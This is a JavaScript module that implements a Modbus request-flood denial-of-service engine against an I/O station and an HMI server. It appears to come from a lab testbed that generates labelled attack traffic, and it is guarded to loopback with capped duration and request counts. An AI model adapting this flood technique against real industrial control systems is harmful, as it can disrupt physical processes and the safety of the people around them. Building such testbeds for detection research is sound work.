// flood.js - shared request-flood engine for the denial attacks (A4 against the
// I/O station :502, A5 against the HMI server :1502). It opens many loopback
// connections and blasts a raw Modbus read ADU as fast as each socket accepts
// (write-backpressure + 'drain'), WITHOUT waiting for responses - this is what
// actually saturates the target's single Modbus worker thread. Reconnects on
// error to keep the pressure up. Everything is bounded in code: loopback-only,
// duration clamped, total requests capped.
import net from 'node:net';
import { assertLoopback, clampDuration, CAPS } from './guard.js';

/**
 * @param {object} o
 * @param {number} o.port         target port (loopback)
 * @param {string} [o.host]       loopback host
 * @param {number} [o.durationMs]
 * @param {number} [o.connections] concurrent connections (clamped 1..64)
 * @param {Buffer} o.aduBytes     the Modbus ADU to blast
 * @param {number} [o.burst]      ADUs concatenated per socket write
 * @param {object} o.meta         attack META (for the label)
 * @param {object} [o.labels]
 * @param {(n:number)=>void} [o.onProgress]
 */
export function runFlood({ port, host = '127.0.0.1', durationMs = 6_000, connections = 32, aduBytes, burst = 1, meta, labels = null, onProgress = null } = {}) {
  assertLoopback(host);
  const dur = clampDuration(durationMs);
  const conns = Math.max(1, Math.min(64, Number(connections) || 32));
  const blast = Buffer.concat(Array.from({ length: Math.max(1, burst) }, () => aduBytes));
  const adusPerWrite = Math.max(1, burst);
  let running = true;
  let sent = 0; // ADUs actually blasted (each socket write carries `burst` of them)
  const sockets = new Set();
  let labelRow = null;

  function spawn() {
    if (!running) return;
    const s = net.connect({ port, host }, () => {
      s.setNoDelay(true);
      const pump = () => {
        if (!running || s.destroyed) return;
        // write until the socket buffer pushes back ('drain' resumes us); each
        // write is `adusPerWrite` Modbus requests, so the cap counts requests
        while (running && sent < CAPS.maxRequests && s.write(blast)) sent += adusPerWrite;
        if (sent >= CAPS.maxRequests) running = false;
      };
      s.on('drain', pump);
      pump();
    });
    s.on('data', () => {}); // drain responses, ignore
    s.on('error', () => {
      sockets.delete(s);
      if (running) setImmediate(spawn); // reconnect to keep the pressure up
    });
    s.on('close', () => {
      sockets.delete(s);
      if (running) setImmediate(spawn);
    });
    sockets.add(s);
  }

  const done = (async () => {
    labelRow = labels?.start(meta.id, meta.technique, meta.target, meta.name) ?? null;
    for (let i = 0; i < conns; i++) spawn();
    const t0 = Date.now();
    await new Promise((resolve) => {
      const timer = setInterval(() => {
        onProgress?.(sent);
        if (!running || Date.now() - t0 >= dur) {
          clearInterval(timer);
          resolve();
        }
      }, 100);
    });
    running = false;
    for (const s of sockets) {
      try {
        s.destroy();
      } catch {
        /* ignore */
      }
    }
    sockets.clear();
    labels?.end(labelRow, `${sent} requests, ${conns} conns`);
    return { requests: sent, connections: conns };
  })();

  return {
    done,
    stop() {
      running = false;
    },
  };
}
